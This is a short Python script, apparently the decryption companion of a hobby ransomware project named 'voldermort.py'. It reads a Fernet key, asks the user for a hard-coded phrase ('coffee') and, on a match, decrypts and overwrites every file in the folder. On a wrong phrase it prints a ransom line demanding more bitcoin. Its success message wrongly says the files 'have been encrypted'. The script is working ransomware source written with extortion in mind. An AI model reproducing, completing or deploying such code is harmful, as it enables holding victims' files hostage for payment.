import os

from cryptography.fernet import Fernet

# lets find some files
files = []

for file in os.listdir():
    if file == "voldermort.py" or file == "thekey.key" or file == "decryption.py":
        continue

    if os.path.isfile(file):
        files.append(file)


with open("thekey.key", "rb") as thekey:
    secret_key = thekey.read()

secretphrase = "coffee"
user_phrase = input("Enter the secret phrase to decrypt your files: \n")

if user_phrase == secretphrase:
    for file in files:
        with open(file, "rb") as thefile:
            contents = thefile.read()
            content_decrypted = Fernet(secret_key).decrypt(contents)
        with open(file, "wb") as thefile:
            thefile.write(content_decrypted)
    print("""
Congrats your files have been encrypted !,Enjoy your coffee.
            """)
else:
    print("Sorry wrong secret phrase.Send me more bitcoin")
